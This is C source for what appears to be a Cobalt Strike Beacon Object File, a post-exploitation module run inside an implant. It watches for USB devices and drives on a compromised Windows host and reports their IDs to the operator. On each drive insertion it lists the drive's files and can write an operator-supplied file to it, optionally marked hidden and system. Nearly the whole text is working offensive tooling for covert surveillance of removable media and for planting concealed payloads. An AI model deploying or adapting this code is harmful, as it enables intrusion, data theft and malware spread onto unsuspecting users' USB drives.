#include <windows.h>
#include <cfgmgr32.h>
#include "beacon.h"
#include "common.h"

/*
    Global variables
*/

#define ACTION_LIST 0x01
#define ACTION_PUT  0x02

int   g_action          = 0;
char *g_fileName        = NULL;
char *g_fileContents    = NULL;
int   g_fileContentsLen = 0;
int   g_hidden          = 0;

/* 
    Retrieve drive letter
*/
CHAR VolumeGetDriveLetter(LPCWSTR symLink) {
    // Strip "\\?\" prefix
    LPCWSTR dosName = (symLink[0]==L'\\' && symLink[1]==L'\\' && symLink[2]==L'?' && symLink[3]==L'\\') ? symLink + 4 : symLink;

    WCHAR symTarget[MAX_PATH];
    WCHAR driveLetter[3] = { L'A', L':', L'\0' };
    WCHAR driveTarget[MAX_PATH];
    
    if (!KERNEL32$QueryDosDeviceW(dosName, symTarget, MAX_PATH))
        return '?';
                      
    // Iterate over possible drive letters 
    for (WCHAR c = L'A'; c <= L'Z'; c++) {
        driveLetter[0] = c;
        MSVCRT$memset(driveTarget, 0, sizeof(driveTarget));
        
        if (KERNEL32$QueryDosDeviceW(driveLetter, driveTarget, MAX_PATH)) {
            if (MSVCRT$wcsncmp(symTarget, driveTarget, MAX_PATH) == 0)
                return (CHAR)c;
        }
    }
    return '?';
}

/*
    Retrieve VID and PID
*/ 
VOID ParseDevicePath(LPCWSTR devicePath, PWORD vid, PWORD pid) {
    *vid = 0;
    *pid = 0;

    LPCWSTR p = MSVCRT$wcsstr(devicePath, L"VID_");
    if (p) {
        p += 4;
        WORD v = 0;
        for (INT i = 0; i < 4; i++) {
            WCHAR c = p[i];
            v <<= 4;
            if (c >= L'0' && c <= L'9')      v |= c - L'0';
            else if (c >= L'A' && c <= L'F') v |= c - L'A' + 10;
            else if (c >= L'a' && c <= L'f') v |= c - L'a' + 10;
        }
        *vid = v;
    }

    p = MSVCRT$wcsstr(devicePath, L"PID_");
    if (p) {
        p += 4;
        WORD v = 0;
        for (INT i = 0; i < 4; i++) {
            WCHAR c = p[i];
            v <<= 4;
            if (c >= L'0' && c <= L'9')      v |= c - L'0';
            else if (c >= L'A' && c <= L'F') v |= c - L'A' + 10;
            else if (c >= L'a' && c <= L'f') v |= c - L'a' + 10;
        }
        *pid = v;
    }
}

/*
    Retrieve human-readable type of connected USB device
*/
VOID GetDeviceDescription(LPCWSTR symLink, LPSTR descOut, DWORD maxLen) {
    // Strip "\\?\" prefix
    LPCWSTR src = (symLink[0]==L'\\' && symLink[1]==L'\\' && symLink[2]==L'?' && symLink[3]==L'\\') ? symLink + 4 : symLink;

    WCHAR instanceId[MAX_PATH];
    DWORD j = 0;
    while (src[j] && j < MAX_PATH - 1) {
        if (src[j] == L'#' && src[j+1] == L'{') break;
        instanceId[j] = (src[j] == L'#') ? L'\\' : src[j];
        j++;
    }
    instanceId[j] = L'\0';

    DEVINST devInst;
    if (CFGMGR32$CM_Locate_DevNodeW(&devInst, instanceId, CM_LOCATE_DEVNODE_NORMAL) != CR_SUCCESS) {
        descOut[0] = '\0';
        return;
    }

    WCHAR descW[MAX_PATH];
    ULONG len = sizeof(descW);
    if (CFGMGR32$CM_Get_DevNode_Registry_PropertyW(devInst, CM_DRP_DEVICEDESC, NULL, descW, &len, 0) != CR_SUCCESS) {
        descOut[0] = '\0';
        return;
    }

    KERNEL32$WideCharToMultiByte(CP_UTF8, 0, descW, -1, descOut, maxLen - 1, NULL, NULL);
    descOut[maxLen - 1] = '\0';
}

/* 
    Retrieve drive directory contents
*/
VOID PrintVolumeContents(LPCSTR path) {
    WCHAR patternW[MAX_PATH];
    INT i = 0;
    while (path[i] && i < MAX_PATH - 2) { patternW[i] = (WCHAR)path[i]; i++; }
    patternW[i++] = L'*';
    patternW[i]   = L'\0';

    BeaconPrintf(CALLBACK_OUTPUT, "\n%-5s   %-25s%-15s%s\n%-5s   %-25s%-15s%s\n", path, "Flags", "Last modified",  "Size", "Name", "-----", "-------------",  "----", "----");

    DWORD fileCount = 0, dirCount = 0;
    WIN32_FIND_DATAW findData;
    HANDLE hFind;

    for (INT pass = 0; pass < 2; pass++) {
        hFind = KERNEL32$FindFirstFileW(patternW, &findData);
        if (hFind == INVALID_HANDLE_VALUE)
            continue;

        while (TRUE) {
            BOOL isDir = (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
            BOOL isDot = findData.cFileName[0] == L'.' && (findData.cFileName[1] == L'\0' || (findData.cFileName[1] == L'.' && findData.cFileName[2] == L'\0'));

            if (!isDot && ((pass == 0) == (isDir != 0))) {
                DWORD attrs = findData.dwFileAttributes;
                CHAR flags[6] = {
                    isDir                             ? 'd' : '-',
                    (attrs & FILE_ATTRIBUTE_ARCHIVE)  ? 'a' : '-',
                    (attrs & FILE_ATTRIBUTE_READONLY) ? 'r' : '-',
                    (attrs & FILE_ATTRIBUTE_HIDDEN)   ? 'h' : '-',
                    (attrs & FILE_ATTRIBUTE_SYSTEM)   ? 's' : '-',
                    '\0'
                };

                FILETIME localFt;
                SYSTEMTIME st;
                KERNEL32$FileTimeToLocalFileTime(&findData.ftLastWriteTime, &localFt);
                KERNEL32$FileTimeToSystemTime(&localFt, &st);

                CHAR name[MAX_PATH * 4];
                KERNEL32$WideCharToMultiByte(CP_UTF8, 0, findData.cFileName, -1, name, sizeof(name) - 1, NULL, NULL);
                name[sizeof(name) - 1] = '\0';

                if (isDir) {
                    BeaconPrintf(CALLBACK_OUTPUT, "%-5s   %02d/%02d/%04d %02d:%02d:%02d      %-15s%s\n", flags, st.wDay, st.wMonth, st.wYear, st.wHour, st.wMinute, st.wSecond, "<DIR>", name);
                    dirCount++;
                } else {
                    BeaconPrintf(CALLBACK_OUTPUT, "%-5s   %02d/%02d/%04d %02d:%02d:%02d      %-15lu%s\n", flags, st.wDay, st.wMonth, st.wYear, st.wHour, st.wMinute, st.wSecond, findData.nFileSizeLow, name);
                    fileCount++;
                }
            }

            if (!KERNEL32$FindNextFileW(hFind, &findData))
                break;
        }
        KERNEL32$FindClose(hFind);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n%lu file(s)\n%lu dir(s)\n", fileCount, dirCount);
}

/*
    Write file to USB drive
*/
VOID PutFile(LPCSTR rootPath, LPCSTR fileName, char *contents, int contentsLen, int hidden) {
    CHAR fullPath[MAX_PATH];
    INT i = 0, j = 0;
    while (rootPath[i] && i < MAX_PATH - 1) { fullPath[i] = rootPath[i]; i++; }
    while (fileName[j]  && i < MAX_PATH - 1) { fullPath[i++] = fileName[j++]; }
    fullPath[i] = '\0';

    HANDLE hFile = KERNEL32$CreateFileA(fullPath, GENERIC_WRITE, 0, NULL, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create file: %s (error: %lu)\n", fullPath, KERNEL32$GetLastError());
        return;
    }

    DWORD written = 0;
    KERNEL32$WriteFile(hFile, contents, (DWORD)contentsLen, &written, NULL);
    KERNEL32$CloseHandle(hFile);

    if (hidden)
        KERNEL32$SetFileAttributesA(fullPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] File created: %s (%lu bytes)\n", fullPath, written);
}

/*
    Regular USB device callback function
*/
DWORD CALLBACK UsbNotifyCallback(HCMNOTIFICATION hNotify, PVOID context, CM_NOTIFY_ACTION action, PCM_NOTIFY_EVENT_DATA eventData, DWORD eventDataSize) {
    LPCWSTR symLink = eventData->u.DeviceInterface.SymbolicLink;
    WORD vid = 0, pid = 0;
    ParseDevicePath(symLink, &vid, &pid);
    
    switch(action){
        case CM_NOTIFY_ACTION_DEVICEINTERFACEARRIVAL:
            CHAR path[MAX_PATH];
            CHAR desc[MAX_PATH];
            
            INT i = 0;
            while (symLink[i] && i < MAX_PATH - 1) {
                path[i] = (CHAR)symLink[i]; i++;
            }
            path[i] = '\0';
            
            GetDeviceDescription(symLink, desc, MAX_PATH);
            BeaconPrintf(CALLBACK_OUTPUT, "[+] USB Device Connected:\n\tVID  : %04X\n\tPID  : %04X\n\tType : %s\n\tPath : %s\n", vid, pid, desc, path);
            break;

        case CM_NOTIFY_ACTION_DEVICEINTERFACEREMOVAL:
            BeaconPrintf(CALLBACK_OUTPUT, "[-] USB Device Disconnected:\n\tVID  : %04X\n\tPID  : %04X\n", vid, pid);
            break;     
        
        default:    
            break;  
    }
    
    BeaconWakeup();
    return ERROR_SUCCESS;
}

/*
    USB drive/volume callback function
*/
DWORD CALLBACK VolumeNotifyCallback(HCMNOTIFICATION hNotify, PVOID context, CM_NOTIFY_ACTION action, PCM_NOTIFY_EVENT_DATA eventData, DWORD eventDataSize) {
    if (action != CM_NOTIFY_ACTION_DEVICEINTERFACEARRIVAL)
        return ERROR_SUCCESS;

    CHAR driveLetter = VolumeGetDriveLetter(eventData->u.DeviceInterface.SymbolicLink);
    CHAR rootPath[4] = { driveLetter, ':', '\\', '\0' };
    CHAR volumeName[MAX_PATH];
    MSVCRT$memset(volumeName, 0, sizeof(volumeName));
    KERNEL32$GetVolumeInformationA(rootPath, volumeName, MAX_PATH, NULL, NULL, NULL, NULL, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] USB Volume Connected:\n\tDrive Letter : %c:\\\n\tVolume Name  : %s\n", driveLetter, volumeName);
    
    // Action: Upload file to the connected drive
    if(g_action & ACTION_PUT){
        BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Action: Creating file %s in %s\n", g_fileName, rootPath); 
        PutFile(rootPath, g_fileName, g_fileContents, g_fileContentsLen, g_hidden);
    }
    
    // Action: List drive directory contents
    if(g_action & ACTION_LIST ){
        BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Action: Listing files and directories in %s\n", rootPath); 
        PrintVolumeContents(rootPath); 
    } 

    BeaconWakeup();
    return ERROR_SUCCESS;
}

/*
    Entry point
*/
VOID go(char* args, int argc) {

    datap parser; 
    HANDLE hStop = BeaconGetStopJobEvent();

    BeaconDataParse(&parser, args, argc); 
    g_action = BeaconDataInt(&parser); 
    g_fileName = BeaconDataExtract(&parser, NULL); 
    g_fileContents = BeaconDataExtract(&parser, &g_fileContentsLen);
    g_hidden = BeaconDataInt(&parser); 

    // Register notification handler for generic USB devices
    CM_NOTIFY_FILTER usbFilter;
    MSVCRT$memset(&usbFilter, 0, sizeof(usbFilter));
    usbFilter.cbSize = sizeof(usbFilter);
    usbFilter.FilterType = CM_NOTIFY_FILTER_TYPE_DEVICEINTERFACE;
    usbFilter.u.DeviceInterface.ClassGuid = USB_DEVICE_GUID;

    HCMNOTIFICATION hUsbNotify = NULL;
    if (CFGMGR32$CM_Register_Notification(&usbFilter, NULL, UsbNotifyCallback, &hUsbNotify) != CR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CM_Register_Notification (USB) failed\n");
        return;
    }

    // Register notification handler for USB drives/volumes
    CM_NOTIFY_FILTER volumeFilter;
    MSVCRT$memset(&volumeFilter, 0, sizeof(volumeFilter));
    volumeFilter.cbSize = sizeof(volumeFilter);
    volumeFilter.FilterType = CM_NOTIFY_FILTER_TYPE_DEVICEINTERFACE;
    volumeFilter.u.DeviceInterface.ClassGuid = VOLUME_GUID;

    HCMNOTIFICATION hVolumeNotify = NULL;
    if (CFGMGR32$CM_Register_Notification(&volumeFilter, NULL, VolumeNotifyCallback, &hVolumeNotify) != CR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CM_Register_Notification (Volume) failed\n");
        CFGMGR32$CM_Unregister_Notification(hUsbNotify);
        return;
    }

    // Wait until stop event is triggered
    KERNEL32$WaitForMultipleObjects(1, &hStop, FALSE, INFINITE);

    // Cleanup
    CFGMGR32$CM_Unregister_Notification(hVolumeNotify);
    CFGMGR32$CM_Unregister_Notification(hUsbNotify);

    BeaconPrintf(CALLBACK_OUTPUT, "[*] BOF execution completed.\n");
    return; 
}
